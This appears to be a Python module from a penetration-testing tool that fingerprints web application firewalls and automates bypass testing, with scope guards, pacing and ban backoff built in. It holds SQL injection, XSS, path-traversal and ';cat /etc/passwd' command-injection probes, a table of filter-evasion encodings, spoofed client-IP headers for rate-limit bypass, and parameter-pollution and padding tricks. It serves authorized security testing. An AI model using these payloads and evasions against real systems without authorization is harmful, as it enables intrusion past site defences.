"""
app/services/waf.py

Firewall / WAF Bypass Intelligence (spec Module 6). Three capabilities:

  * detect_protection(target)          — passively + with one benign canary, decide
                                         whether a WAF/CDN/protection sits in front of
                                         the target, and name it if its fingerprint is
                                         known (the "custom firewall parser").
  * test_protection_boundary(target)   — send a small set of well-known *detection*
                                         probes and report which ones the protection
                                         blocks vs. lets through — i.e. where the
                                         filtering boundary is. Observational only:
                                         it reports status/length deltas, it does not
                                         exploit anything.
  * suggest_bypass_technique(...)      — thin re-export of the deterministic bypass
                                         library in bypass.py, so Module 6's three
                                         functions live together.

Everything here is for authorized testing, is rate-limited by the caller, and never
fires a working exploit — it only characterises the protection layer so an analyst
can plan. Scope is enforced by the calling route; a scope_guard may also be passed.
"""

import re
import time
import urllib.parse
from typing import Optional

import httpx

from app.core.scope_guard import scoped_get, ScopeEscapeError
from app.core.engagement import request_headers
from app.services.bypass import suggest_waf_bypass as suggest_bypass_technique  # re-export

# Known WAF/CDN fingerprints: (label, header-name-substr, header-value-regex).
# Value regex is matched case-insensitively against the header value; an empty
# regex means "presence of the header is enough".
_WAF_SIGNATURES = [
    ("Cloudflare", "server", r"cloudflare"),
    ("Cloudflare", "cf-ray", r""),
    ("AWS WAF / CloudFront", "server", r"cloudfront"),
    ("AWS WAF", "x-amzn-waf-action", r""),
    ("Akamai", "server", r"akamaighost"),
    ("Imperva Incapsula", "x-iinfo", r""),
    ("Imperva Incapsula", "set-cookie", r"incap_ses|visid_incap"),
    ("Sucuri", "server", r"sucuri"),
    ("Sucuri", "x-sucuri-id", r""),
    ("F5 BIG-IP ASM", "set-cookie", r"ts[0-9a-f]{8}|bigipserver"),
    ("Barracuda", "set-cookie", r"barra_counter_session"),
    ("ModSecurity", "server", r"mod_security|modsecurity"),
    ("Wallarm", "server", r"wallarm"),
    ("Fortinet FortiWeb", "set-cookie", r"fortiwafsid"),
]

# Benign detection probes — malicious-*looking* but inert strings used purely to see
# whether a protection layer reacts (same idea as nmap http-waf-detect). They target
# a throwaway query param, never a real sink.
_BOUNDARY_PROBES = [
    ("sqli", "1' OR '1'='1"),
    ("xss", "<script>alert(1)</script>"),
    ("lfi", "../../../../etc/passwd"),
    ("rce", ";cat /etc/passwd"),
    ("generic-sqli-union", "' UNION SELECT NULL--"),
]

_PROBE_PARAM = "q"


def parse_waf_signals(headers: dict, body: str = "", status_code: int = 0) -> list[dict]:
    """The 'custom firewall parser': turn raw HTTP response signals into a list of
    detected-protection hints. Pure function, no network — unit-testable."""
    hits = []
    # Normalise headers to a lower-keyed dict; join duplicate values.
    norm = {}
    for k, v in headers.items():
        norm.setdefault(k.lower(), []).append(str(v))
    for label, hdr, pattern in _WAF_SIGNATURES:
        values = norm.get(hdr.lower())
        if not values:
            continue
        joined = " ; ".join(values)
        if not pattern or re.search(pattern, joined, re.I):
            hits.append({"waf": label, "via": hdr, "evidence": joined[:200]})
    # Body-level block pages. Scan a large slice — block messages often sit AFTER
    # lots of inline CSS/HTML in a styled error page (a 5 KB cap misses them).
    blob = (body or "")[:200_000].lower()
    for needle, label in [("attention required", "Cloudflare"),
                          ("access denied", "generic WAF block page"),
                          ("request blocked", "generic WAF block page"),
                          ("blocked by", "generic WAF block page"),
                          ("web application firewall", "generic WAF block page"),
                          ("incident id", "Imperva/Incapsula"),
                          ("mod_security", "ModSecurity"),
                          ("unishield", "UniShield WAF"),
                          ("cloudflare", "Cloudflare"),
                          ("sucuri", "Sucuri"),
                          ("akamai", "Akamai")]:
        if needle in blob:
            hits.append({"waf": label, "via": "body", "evidence": needle})
    # De-dup by waf label.
    seen, out = set(), []
    for h in hits:
        if h["waf"] in seen:
            continue
        seen.add(h["waf"])
        out.append(h)
    return out


_UA = {"User-Agent": "Mozilla/5.0 (compatible; aco-waf)"}


def _probe_headers(base: Optional[dict] = None) -> dict:
    """Merge the engagement's identification + authenticated-session headers onto a
    probe's base headers, so WAF testing runs as the authorized (optionally
    logged-in) client. Auth headers win over defaults if they collide."""
    return {**(base or _UA), **request_headers()}

# HTTP status codes a WAF/protection layer typically returns when it blocks.
_BLOCK_CODES = (403, 406, 419, 429, 501)


def _send_probe(target: str, payload: str, inject: str, param: str, timeout: int):
    """Send `payload` at the chosen injection point. inject='query' puts it in a
    query parameter; inject='path' appends it to the URL path (like a WAF that
    inspects the path, e.g. /services=<script>…). Returns the httpx Response."""
    if inject == "path":
        base = target.split("?", 1)[0].rstrip("/")
        url = f"{base}/{payload}"            # httpx url-encodes the payload in the path
        return scoped_get(url, timeout=timeout, headers=_probe_headers())
    return scoped_get(target, params={param: payload}, timeout=timeout,
                      headers=_probe_headers())


class BackoffGuard:
    """Auto-backoff / circuit breaker for WAF testing.

    Real WAFs escalate from blocking individual payloads to banning the whole
    source IP (reputation/rate based). This guard watches responses and TRIPS —
    telling callers to stop sending — when it sees signs of a ban, so the tool
    does not deepen an IP block:

    * a *benign* request (baseline/clean) is blocked  -> IP already banned
    * too many *consecutive* blocks (benign or not)   -> likely being banned now
    * an HTTP 429 (rate limited)                       -> honour Retry-After, then
      count toward the streak

    During normal testing a blocked attack payload followed by a passing evasion
    is expected and resets the streak; only a sustained block run or a blocked
    benign request trips the breaker.
    """

    def __init__(self, max_block_streak: int = 6, max_sleep: float = 8.0):
        self.max_block_streak = max_block_streak
        self.max_sleep = max_sleep
        self.block_streak = 0
        self.requests = 0
        self.blocks = 0
        self.slept = 0.0
        self.tripped = False
        self.reason: Optional[str] = None

    def _trip(self, reason: str):
        if not self.tripped:
            self.tripped = True
            self.reason = reason

    def note(self, status_code: int, headers: Optional[dict] = None,
             benign: bool = False) -> bool:
        """Record one response. Returns False once the breaker has tripped."""
        self.requests += 1
        if status_code in _BLOCK_CODES:
            self.blocks += 1
            self.block_streak += 1
            if status_code == 429 and headers:
                ra = headers.get("retry-after") or headers.get("Retry-After")
                try:
                    wait = min(float(ra), self.max_sleep) if ra else 1.0
                except (TypeError, ValueError):
                    wait = 1.0
                if wait > 0:
                    time.sleep(wait)
                    self.slept += wait
            if benign:
                self._trip("a benign request was blocked — source IP appears banned "
                           "by the WAF; stopping to avoid deepening the ban")
            elif self.block_streak >= self.max_block_streak:
                self._trip(f"{self.block_streak} consecutive blocked requests — the WAF "
                           "is likely rate/reputation-banning this IP; stopping")
        else:
            self.block_streak = 0
        return not self.tripped

    def status(self) -> dict:
        return {"tripped": self.tripped, "reason": self.reason,
                "requests": self.requests, "blocks": self.blocks,
                "slept_seconds": round(self.slept, 1)}


def _governed_send(target: str, payload: str, inject: str, param: str,
                   timeout: int, guard: Optional["BackoffGuard"], benign: bool = False,
                   pacer=None):
    """Send a probe through the backoff guard. Returns (response_or_None, ok).
    ok is False when the guard has tripped and no request was sent / should follow.

    `pacer` (an engagement.Pacer) proactively throttles to the program's RPS cap
    BEFORE each request, so the evasion sweep stays low-and-slow within scope rather
    than bursting — the counterpart to the -rate-limit flags the CLI tools carry.
    The BackoffGuard remains the reactive safety net (429 Retry-After, ban streak)."""
    if guard is not None and guard.tripped:
        return None, False
    if pacer is not None:
        pacer.wait()
    r = _send_probe(target, payload, inject, param, timeout)
    ok = True if guard is None else guard.note(r.status_code, dict(r.headers), benign=benign)
    return r, ok


def detect_protection(target: str, timeout: int = 15) -> dict:
    """Decide whether a protection layer fronts `target` and name it if possible.
    Probes BOTH a query parameter and the URL path, because some WAFs only inspect
    one of them."""
    try:
        clean = scoped_get(target, timeout=timeout, headers=_probe_headers())
    except Exception as e:
        return {"target": target, "protected": None, "error": f"request failed: {e}"}

    block = (403, 406, 419, 429, 501)
    signals = parse_waf_signals(dict(clean.headers), clean.text, clean.status_code)

    # Case 1: the CLEAN homepage is itself a block page / 403. That means either the
    # whole source IP is blocked (reputation/rate ban) or the WAF challenges every
    # request. Either way: protected, and the operator must know the IP is burned.
    ip_blocked = clean.status_code in block and bool(
        parse_waf_signals(dict(clean.headers), clean.text, clean.status_code))

    # Case 2: clean passes but a malicious canary is blocked (query or path).
    canary_reacted = False
    reacted_via = None
    if not ip_blocked and clean.status_code not in block:
        for inject in ("query", "path"):
            try:
                c = _send_probe(target, "<script>acoprobe</script>", inject, _PROBE_PARAM, timeout)
            except Exception:
                continue
            if c.status_code in block or parse_waf_signals(dict(c.headers), c.text, c.status_code):
                canary_reacted = True
                reacted_via = inject
                signals += parse_waf_signals(dict(c.headers), c.text, c.status_code)
                break

    protected = bool(signals) or canary_reacted or ip_blocked
    names = sorted({s["waf"] for s in signals}) or (["unknown/behavioural"] if (canary_reacted or ip_blocked) else [])
    note = "Detection only; benign canary in query AND path. Apply within authorized scope."
    if ip_blocked:
        note = ("This source IP appears BLOCKED by the WAF — even a clean request returns a "
                "block page (reputation/rate ban). Stop probing from this IP; back off, or "
                "test from an allowed IP. Earlier scans likely triggered the ban.")
    return {
        "target": target,
        "protected": protected,
        "detected": names,
        "signals": signals,
        "canary_reacted": canary_reacted,
        "reacted_via": reacted_via,     # "query" | "path" | None — where the WAF triggered
        "ip_blocked": ip_blocked,       # whole-IP ban: even clean requests are blocked
        "clean_status": clean.status_code,
        "note": note,
    }


# --- Adaptive bypass testing --------------------------------------------------
# Concrete evasion encoders. Each returns a mutated form of a probe so we can test
# whether a given encoding slips past the WAF's filter. These change only the
# *encoding* of a detection probe; nothing here confirms or performs exploitation.
def _url(p: str) -> str:
    return urllib.parse.quote(p, safe="")


def _double_url(p: str) -> str:
    return urllib.parse.quote(urllib.parse.quote(p, safe=""), safe="")


def _triple_url(p: str) -> str:
    return urllib.parse.quote(_double_url(p), safe="")


def _mixed_case(p: str) -> str:
    return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(p))


# category -> list of (technique_label, transform(probe)->payload)
# These change only the ENCODING / SYNTAX of a detection probe so we can report
# which forms the WAF fails to catch. They never add exploitation — a "bypassed"
# result means the request was not blocked, NOT a confirmed vuln.
_EVASIONS = {
    "sqli": [
        ("inline-comment", lambda p: p.replace(" ", "/**/")),
        ("versioned-comment", lambda p: re.sub(r"(?i)\b(OR|AND|UNION|SELECT|NULL)\b",
                                                r"/*!50000\1*/", p)),
        ("mixed-case", _mixed_case),
        ("logical-operator-swap", lambda p: p.replace(" OR ", "||").replace(" AND ", "&&")),
        ("whitespace-tab", lambda p: p.replace(" ", "\t")),
        ("whitespace-newline", lambda p: p.replace(" ", "\n")),
        ("whitespace-nbsp", lambda p: p.replace(" ", "\xa0")),
        ("url-encode", _url),
        ("double-url-encode", _double_url),
        ("triple-url-encode", _triple_url),
        ("comment-suffix", lambda p: p + "-- -"),
    ],
    "xss": [
        ("tag-case", lambda p: p.replace("script", "ScRiPt")),
        ("img-onerror", lambda p: "<img src=x onerror=alert(1)>"),
        ("svg-onload", lambda p: "<svg/onload=alert(1)>"),
        ("body-onpageshow", lambda p: "<body onpageshow=alert(1)>"),
        ("details-ontoggle", lambda p: "<details open ontoggle=alert(1)>"),
        ("fullwidth-unicode", lambda p: p.replace("<", "＜").replace(">", "＞")),
        ("html-entity", lambda p: p.replace("<", "&lt;").replace(">", "&gt;")),
        ("url-encode", _url),
        ("double-url-encode", _double_url),
        ("triple-url-encode", _triple_url),
    ],
    "lfi": [
        ("url-encode-slash", lambda p: p.replace("/", "%2f")),
        ("double-encode-slash", lambda p: p.replace("/", "%252f")),
        ("overlong-utf8-slash", lambda p: p.replace("/", "%c0%af")),
        ("iis-unicode-slash", lambda p: p.replace("/", "%u2215")),
        ("backslash-slash", lambda p: p.replace("/", "\\")),
        ("dot-encode", lambda p: p.replace(".", "%2e")),
        ("dot-slash-bypass", lambda p: p.replace("../", "....//")),
        ("null-byte-suffix", lambda p: p + "\x00"),
        ("url-encode", _url),
    ],
    "rce": [
        ("ifs-substitution", lambda p: p.replace(" ", "${IFS}")),
        ("quote-insertion", lambda p: p.replace("cat", "c''at")),
        ("backslash-insertion", lambda p: p.replace("cat", "c\\at")),
        ("brace-expansion", lambda p: "{cat,/etc/passwd}"),
        ("newline-separator", lambda p: p.replace(";", "\n")),
        ("tab-ifs", lambda p: p.replace(" ", "\t")),
        ("url-encode", _url),
        ("double-url-encode", _double_url),
    ],
}
# Probe categories that reuse another category's evasions.
_EVASION_ALIASES = {"generic-sqli-union": "sqli"}


def adaptive_boundary_test(target: str, param: Optional[str] = None,
                           categories: Optional[list] = None,
                           inject: str = "both",
                           timeout: int = 15) -> dict:
    """Semi-automated, NON-DESTRUCTIVE WAF-bypass test across injection points.

    For each vuln class AND each injection point (query parameter and/or URL path):
    send the raw probe; if the WAF blocks it, try evasion-encoded variants and report
    which slip past. Testing the path too matters because some WAFs (e.g. UniShield)
    inspect the path but not query params, or vice-versa. "bypassed" = request not
    blocked by the WAF, NOT a confirmed vulnerability. inject: query | path | both.
    """
    p = param or _PROBE_PARAM
    points = ["query", "path"] if inject == "both" else [inject]
    guard = BackoffGuard()
    # Proactively pace every probe to the engagement RPS cap (no-op in local lab),
    # so the sweep never bursts past the program's limit. Reactive backoff below
    # still handles a WAF that bans anyway.
    from app.core.engagement import Pacer
    pacer = Pacer()

    # Benign baselines up front. A baseline that is itself blocked means the IP is
    # already banned -> the guard trips and we abort before sending any payloads.
    baselines = {}
    for pt in points:
        try:
            r, _ = _governed_send(target, "aco-baseline-123", pt, p, timeout, guard, benign=True, pacer=pacer)
            baselines[pt] = r.status_code if r is not None else None
        except Exception:
            baselines[pt] = None

    wanted = categories or [c for c, _ in _BOUNDARY_PROBES]
    probe_map = dict(_BOUNDARY_PROBES)
    report = []
    aborted = guard.tripped
    for category in wanted:
        if guard.tripped:
            aborted = True
            break
        probe = probe_map.get(category)
        if probe is None:
            continue
        for pt in points:
            if guard.tripped:
                aborted = True
                break
            base_blocked = baselines.get(pt) in _BLOCK_CODES
            try:
                raw, ok = _governed_send(target, probe, pt, p, timeout, guard, pacer=pacer)
                if raw is None:
                    aborted = True
                    break
                raw_blocked = raw.status_code in _BLOCK_CODES and not base_blocked
            except Exception as e:
                report.append({"category": category, "inject": pt, "error": str(e)})
                continue

            entry = {
                "category": category, "inject": pt, "probe": probe,
                "raw_status": raw.status_code, "raw_blocked": raw_blocked,
                "variants": [], "bypassed_techniques": [],
            }
            if not raw_blocked:
                entry["result"] = f"not blocked at {pt} (WAF not filtering this class here)"
                report.append(entry)
                continue

            evasions = _EVASIONS.get(_EVASION_ALIASES.get(category, category), [])
            for label, transform in evasions:
                if guard.tripped:
                    aborted = True
                    break
                try:
                    payload = transform(probe)
                    r, ok = _governed_send(target, payload, pt, p, timeout, guard, pacer=pacer)
                    if r is None:
                        aborted = True
                        break
                except Exception as e:
                    entry["variants"].append({"technique": label, "error": str(e)})
                    continue
                blocked = r.status_code in _BLOCK_CODES
                entry["variants"].append({
                    "technique": label, "payload": payload[:200],
                    "status_code": r.status_code, "blocked": blocked, "bypassed": not blocked,
                })
                if not blocked:
                    entry["bypassed_techniques"].append(label)

            entry["result"] = (
                f"WAF bypassable at {pt} via: " + ", ".join(entry["bypassed_techniques"])
                if entry["bypassed_techniques"]
                else f"WAF blocked all tested evasions at {pt}")
            report.append(entry)

        # Benign re-check between categories: catches the WAF escalating to an IP ban
        # mid-run. If a harmless request is now blocked, the guard trips and we stop.
        if not guard.tripped and points:
            try:
                _governed_send(target, "aco-recheck-ok", points[0], p, timeout, guard, benign=True, pacer=pacer)
            except Exception:
                pass

    any_bypass = any(e.get("bypassed_techniques") for e in report)
    result = {
        "target": target,
        "param": p,
        "inject_points": points,
        "baselines": baselines,
        "waf_active": any(e.get("raw_blocked") for e in report),
        "classes": report,
        "any_bypass_found": any_bypass,
        "aborted": aborted or guard.tripped,
        "backoff": guard.status(),
        "note": "Benign evasion-encoded detection probes in query and/or path. 'bypassed' = "
                "request not blocked by the WAF, NOT a confirmed vulnerability. Human "
                "validation required; run only within authorized scope.",
    }
    if result["aborted"]:
        result["note"] = ("ABORTED by auto-backoff: " + (guard.reason or "WAF ban detected")
                          + ". Partial results below. Stop testing from this IP; wait for the "
                          "ban to clear or use an allowed IP. " + result["note"])
    return result


def test_protection_boundary(target: str, param: Optional[str] = None,
                             timeout: int = 15) -> dict:
    """Send benign detection probes and report which are blocked vs. pass through.

    Observational: reports HTTP status + response-length delta per probe category,
    revealing where the filtering boundary is. Never exploits — the probes are inert
    strings on a throwaway query parameter.
    """
    p = param or _PROBE_PARAM
    # Baseline with a harmless value.
    _boundary_ua = {"User-Agent": "Mozilla/5.0 (compatible; aco-waf-boundary)"}
    try:
        base = scoped_get(target, params={p: "aco-baseline-123"}, timeout=timeout,
                          headers=_probe_headers(_boundary_ua))
    except Exception as e:
        return {"target": target, "error": f"baseline request failed: {e}"}

    base_len = len(base.text or "")
    base_code = base.status_code
    results = []
    for category, probe in _BOUNDARY_PROBES:
        try:
            r = scoped_get(target, params={p: probe}, timeout=timeout,
                           headers=_probe_headers(_boundary_ua))
            blocked = (r.status_code in (403, 406, 419, 429, 501)
                       and base_code not in (403, 406, 419, 429, 501))
            results.append({
                "category": category, "probe": probe,
                "status_code": r.status_code,
                "length_delta": len(r.text or "") - base_len,
                "blocked": blocked,
            })
        except Exception as e:
            results.append({"category": category, "probe": probe, "error": str(e)})

    blocked = [r for r in results if r.get("blocked")]
    return {
        "target": target,
        "param": p,
        "baseline": {"status_code": base_code, "length": base_len},
        "probes": results,
        "blocked_count": len(blocked),
        "passed_count": len(results) - len(blocked),
        "boundary": "protection blocks: " + (", ".join(r["category"] for r in blocked)
                                             if blocked else "none (no probe blocked)"),
        "note": "Benign detection probes only; no exploitation performed.",
    }


# --- Rate-limiting robustness test (DETECTION) --------------------------------
# Does the app's rate limiting actually hold, or does it key its counter on a
# client-supplied / spoofable value so a request that presents as a *different
# client* slips through? That is a standard, reportable authorized-testing finding
# (OWASP API4:2023 "Unrestricted Resource Consumption").
#
# This is NOT an evasion engine: it is bounded by a hard request budget, it reports
# a HYPOTHESIS for a human to validate, and it ABORTS the moment it sees the source
# IP is already blocked at the edge — header tricks do not lift a WAF IP-ban, and we
# will not try to deepen or circumvent one.

# Rotating source IPs are from RFC 5737 TEST-NET-3 (203.0.113.0/24) — a reserved
# documentation range, so we never forge a real third party's address.
def _rl_test_ip(n: int) -> str:
    return f"203.0.113.{(n % 254) + 1}"


# The "varieties" of rate-limit bypass. Each header vector makes us look like a new
# client to a backend that trusts a forwarded-IP header for its limit bucket; the
# non-header vector changes the URL so a per-exact-path counter is sidestepped.
# (label, kind, build) — build(n) returns extra headers for "header" kind.
def _rl_vectors():
    def hdr(name, fmt="{ip}"):
        return (name, "header", lambda n, _name=name, _fmt=fmt: {_name: _fmt.format(ip=_rl_test_ip(n))})

    vectors = [
        hdr("X-Forwarded-For"),
        hdr("X-Real-IP"),
        hdr("True-Client-IP"),          # Akamai / Cloudflare Enterprise
        hdr("CF-Connecting-IP"),        # Cloudflare
        hdr("X-Client-IP"),
        hdr("X-Originating-IP"),
        hdr("X-Remote-IP"),
        hdr("X-Remote-Addr"),
        hdr("X-Cluster-Client-IP"),
        hdr("Client-IP"),
        hdr("Forwarded", "for={ip}"),   # RFC 7239
        hdr("X-Forwarded-Host"),
        # Common parser quirks: trust the FIRST or the LAST IP in a chain.
        ("X-Forwarded-For (chain, spoof-first)", "header",
         lambda n: {"X-Forwarded-For": f"{_rl_test_ip(n)}, 127.0.0.1"}),
        ("X-Forwarded-For (chain, spoof-last)", "header",
         lambda n: {"X-Forwarded-For": f"127.0.0.1, {_rl_test_ip(n)}"}),
        ("unique-query (per-URL counter)", "cachebust", None),
    ]
    return vectors


def rate_limit_bypass_test(target: str, budget: int = 30, burst: int = 10,
                           timeout: int = 10) -> dict:
    """Bounded, non-destructive test of whether `target`'s rate limiting can be
    bypassed by presenting as a different client. Reports a HYPOTHESIS finding.

    Flow (hard-capped at `budget` total requests):
      1. One clean request. If it is already blocked, the source IP is edge-banned
         -> abort (we do not try to evade an active ban; header tricks won't anyway).
      2. A short clean burst to trip the limit and see where it starts blocking.
      3. If a limit was hit, test each bypass *variety*: send one clean CONTROL
         (should still be blocked) and one spoofed-identity request. The variety is
         'bypassable' only when the control stays blocked but the spoofed request
         gets through — so a mere time-window reset is not mis-reported as a bypass.

    Authorized scope only. Scope (incl. redirects) is enforced via scoped_get.
    """
    budget = max(8, min(int(budget or 30), 60))        # hard clamp — never a flood
    burst = max(3, min(int(burst or 10), budget))
    sent = {"n": 0}

    def _hit(extra_headers=None, cache_bust=False):
        if sent["n"] >= budget:
            return "budget"
        sent["n"] += 1
        headers = _probe_headers()
        if extra_headers:
            headers.update(extra_headers)
        url = target
        if cache_bust:
            url = f"{target}{'&' if '?' in target else '?'}__rl={sent['n']}"
        try:
            return scoped_get(url, timeout=timeout, headers=headers).status_code
        except ScopeEscapeError:
            return "scope-escape"
        except Exception:
            return None

    # 1) pre-existing edge-ban check
    first = _hit()
    if first in _BLOCK_CODES:
        return {
            "target": target, "rate_limited": None, "bypassable": None,
            "aborted": True, "requests_sent": sent["n"],
            "note": "First clean request was already blocked -> this source IP appears "
                    "banned/blocked at the edge (e.g. a WAF IP ban). ABORTED: forged "
                    "client-IP headers do NOT lift an IP-level ban, and we will not try "
                    "to deepen or circumvent it. Wait for the ban to clear, or test from "
                    "an authorized IP.",
        }
    if not isinstance(first, int):
        return {"target": target, "error": "baseline request failed or out of scope",
                "requests_sent": sent["n"]}

    # 2) clean burst to trip the limit
    baseline = [first]
    block_at = None
    while sent["n"] < burst:
        s = _hit()
        if not isinstance(s, int):
            break
        baseline.append(s)
        if s in _BLOCK_CODES:
            block_at = len(baseline)
            break

    if block_at is None:
        return {
            "target": target, "rate_limited": False, "bypassable": None,
            "requests_sent": sent["n"], "baseline_statuses": baseline,
            "note": f"No rate limiting observed within {sent['n']} rapid requests "
                    "(no 429/403). Either there is no per-client limit on this endpoint "
                    "or it is higher than the test budget — nothing to bypass. Point this "
                    "at a throttled endpoint (login/OTP/password-reset) to exercise it.",
        }

    # 3) limit confirmed -> probe each bypass variety
    vectors, bypassable, inconclusive = [], [], []
    for label, kind, build in _rl_vectors():
        if sent["n"] >= budget - 1:          # need room for control + probe
            vectors.append({"vector": label, "result": "skipped (budget exhausted)"})
            continue
        control = _hit()                      # clean — limit should still bite
        if control == "budget":
            vectors.append({"vector": label, "result": "skipped (budget exhausted)"})
            continue
        if kind == "cachebust":
            probe = _hit(cache_bust=True)
        else:
            probe = _hit(extra_headers=build(sent["n"]))

        if not isinstance(control, int) or not isinstance(probe, int):
            result = "incomplete"
        elif control not in _BLOCK_CODES:
            result = "inconclusive (limit window reset between probes)"
            inconclusive.append(label)
        elif probe not in _BLOCK_CODES:
            result = "BYPASSABLE"
            bypassable.append(label)
        else:
            result = "blocked (holds)"
        vectors.append({"vector": label, "kind": kind,
                        "control_status": control, "probe_status": probe,
                        "result": result})

    return {
        "target": target,
        "rate_limited": True,
        "limit_blocks_after_about": max(block_at - 1, 0),  # ~requests allowed before block
        "requests_sent": sent["n"],
        "budget": budget,
        "baseline_statuses": baseline,
        "vectors": vectors,
        "bypassable_via": bypassable,
        "inconclusive_vectors": inconclusive,
        "bypassable": bool(bypassable),
        "note": "DETECTION only. 'BYPASSABLE' = a forged-client request succeeded while a "
                "clean control was still blocked, i.e. the app keys its rate limit on a "
                "spoofable header — a HYPOTHESIS to validate manually and report (OWASP "
                "API4:2023). Bounded test, not an evasion engine; it does not lift a WAF "
                "IP-ban. Run only within authorized scope and program rules.",
    }


# --- Parser-differential / rule-logic-gap test (DETECTION) --------------------
# Reports places where the WAF and the backend disagree, or where a rule has a
# coverage hole, so the gap can be reported and the rule tuned. Strictly
# non-destructive: GET-only status probing. It does NOT perform request smuggling
# or Transfer-Encoding desync (those can corrupt other users' requests / shared
# infrastructure), and it does NOT discover or hit the origin behind the WAF
# (going around the protection). Those are deliberately out of scope here.
def parser_differential_probe(target: str, param: Optional[str] = None,
                              timeout: int = 15) -> dict:
    """Detect WAF rule-logic gaps non-destructively and report them as HYPOTHESES.

    Probes (GET only, ~9 requests total):
      - HPP: duplicate the parameter (probe first vs last). Many WAFs inspect only
        one occurrence while the backend takes the other.
      - method-override: resend with X-HTTP-Method-Override / X-Original-URL — some
        rulesets are scoped to a method and can be sidestepped.
      - inspection size cutoff: pad the value with benign bytes; a WAF that stops
        inspecting after N KB lets a buried payload through past the cutoff.

    A gap finding is only meaningful when the plain probe is itself blocked, so the
    baseline block state is reported alongside. Authorized scope only.
    """
    p = param or _PROBE_PARAM
    probe = "1' OR '1'='1"
    benign = "aco-benign-123"
    out: dict = {"target": target, "param": p, "probe": probe, "findings": []}

    def status(extra_headers: Optional[dict] = None, **kw):
        headers = _probe_headers()
        if extra_headers:
            headers.update(extra_headers)
        try:
            return scoped_get(target, timeout=timeout, headers=headers, **kw).status_code
        except ScopeEscapeError:
            return "scope-escape"
        except Exception as e:  # noqa: BLE001 — report, don't crash the probe suite
            return f"err:{type(e).__name__}"

    base = status(params={p: probe})
    base_blocked = isinstance(base, int) and base in _BLOCK_CODES
    out["baseline"] = {"status": base, "blocked": base_blocked}

    def _note_gap(label: str, s) -> None:
        if base_blocked and isinstance(s, int) and s not in _BLOCK_CODES:
            out["findings"].append(f"{label}: passed ({s}) while the plain probe was blocked ({base})")

    # 1) HTTP Parameter Pollution — httpx sends a list value as a repeated key.
    hpp_last = status(params={p: [benign, probe]})      # ?p=benign&p=probe
    hpp_first = status(params={p: [probe, benign]})      # ?p=probe&p=benign
    out["hpp"] = {"probe_last": hpp_last, "probe_first": hpp_first}
    _note_gap("HPP (probe in last position)", hpp_last)
    _note_gap("HPP (probe in first position)", hpp_first)

    # 2) Method-override headers.
    mo = {}
    for h, v in (("X-HTTP-Method-Override", "PUT"),
                 ("X-Method-Override", "PUT"),
                 ("X-Original-URL", "/aco-mo")):
        s = status(extra_headers={h: v}, params={p: probe})
        mo[h] = s
        _note_gap(f"method-override via {h}: {v}", s)
    out["method_override"] = mo

    # 3) Inspection size cutoff — bury the payload behind benign padding.
    sc = {}
    for n in (2048, 16384, 65536):
        s = status(params={p: ("A" * n) + probe})
        sc[str(n)] = s
        _note_gap(f"inspection-size cutoff (~{n}B padding)", s)
    out["size_cutoff"] = sc

    out["note"] = (
        "DETECTION only: non-destructive GET probes reporting WAF rule-logic gaps "
        "(HPP, method-override, inspection size cutoff) as HYPOTHESES to validate and "
        "report. No request smuggling, no origin-bypass. Gap findings are meaningful "
        "only when the plain probe is blocked.")
    if not base_blocked:
        out["note"] = ("Plain probe was NOT blocked by the WAF here, so gap findings are "
                       "N/A (nothing to bypass). " + out["note"])
    return out
